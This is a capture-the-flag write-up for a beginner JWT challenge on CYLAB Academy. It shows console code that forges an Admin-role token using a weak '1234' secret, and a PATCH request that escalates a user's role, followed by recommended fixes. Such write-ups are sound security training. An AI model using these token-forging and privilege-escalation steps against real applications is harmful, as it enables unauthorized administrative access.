# BookShelf – JWT Authentication Exploitation

**Platform:** CYLAB Academy  
**Category:** Web Exploitation / Authentication  
**Difficulty:** Beginner  
**Topics:** JWT, Weak Secret Key, Privilege Escalation, Broken Access Control

## Challenge Overview

The objective of this challenge was to gain administrative privileges on the BookShelf web application and retrieve the hidden flag.

During the investigation, I explored JWT authentication, identified a weak signing secret, and demonstrated how improper authorization controls could allow privilege escalation.

## Tools Used

- Browser Developer Tools
- Python 3
- CYLAB WebShell
- JavaScript Fetch API
- JWT (JSON Web Token)

## Solution – Step by Step

### Step 1 – Extract the JWT

Opened the browser Developer Console and executed:

```javascript
localStorage.getItem("auth-token")
```

This returned the JWT used for authentication.

### Step 2 – Analyze and Forge the JWT

Decoded the JWT header and payload using Python.

The challenge used a weak signing secret (`1234`), allowing me to demonstrate how an attacker could forge a token with modified claims.

Modified claims:

```json
{
  "role": "Admin",
  "userId": 2
}
```

Generated a new HMAC-SHA256 signature using the weak secret.

**Note:** This technique demonstrates the security impact of weak JWT signing secrets in the authorized challenge environment.

### Step 3 – Replace the JWT

Updated the authentication token in browser local storage:

```javascript
localStorage.setItem("auth-token", "FORGED_JWT");
location.reload();
```

### Step 4 – Test Role Update Authorization

Used the browser console to send a PATCH request to the role-update endpoint.

```javascript
fetch("/base/users/role", {
  method: "PATCH",
  headers: {
    "Authorization": "Bearer " + "FORGED_JWT",
    "Content-Type": "application/json"
  },
  body: JSON.stringify({
    id: 1,
    role: "Admin"
  })
}).then(async r => {
  console.log(
    "STATUS:", r.status,
    "RESPONSE:", await r.text()
  );
});
```

The server returned:

```text
STATUS: 200
RESPONSE: {"type":"SUCCESS","payload":"Role successfully updated."}
```

### Step 5 – Retrieve the Flag

1. Returned to the BookShelf website.
2. Logged out.
3. Logged in using the challenge-provided credentials.
4. Opened the Books section.
5. Selected the Flag book.

**Result:** Successfully completed the challenge and retrieved the flag.

## Security Lessons Learned

This challenge helped me understand:

- JWT structure and signature verification.
- The security risks of weak JWT signing secrets.
- Privilege escalation through manipulated JWT claims.
- Broken access control in API endpoints.
- The importance of server-side authorization.

## Recommended Security Fixes

- Use strong, randomly generated JWT signing secrets.
- Never trust client-controlled role or user ID claims without proper validation.
- Enforce role-based access control (RBAC) on the server.
- Restrict role-update operations to authorized administrators.
- Validate the requested user ID and role changes.

## What I Learned

This challenge gave me practical experience with JWT authentication, API testing, and privilege escalation.

I learned how small authentication and authorization weaknesses can lead to administrative access.

**Disclaimer:** This writeup documents an authorized cybersecurity training challenge. All testing was performed within the CYLAB Academy challenge environment.
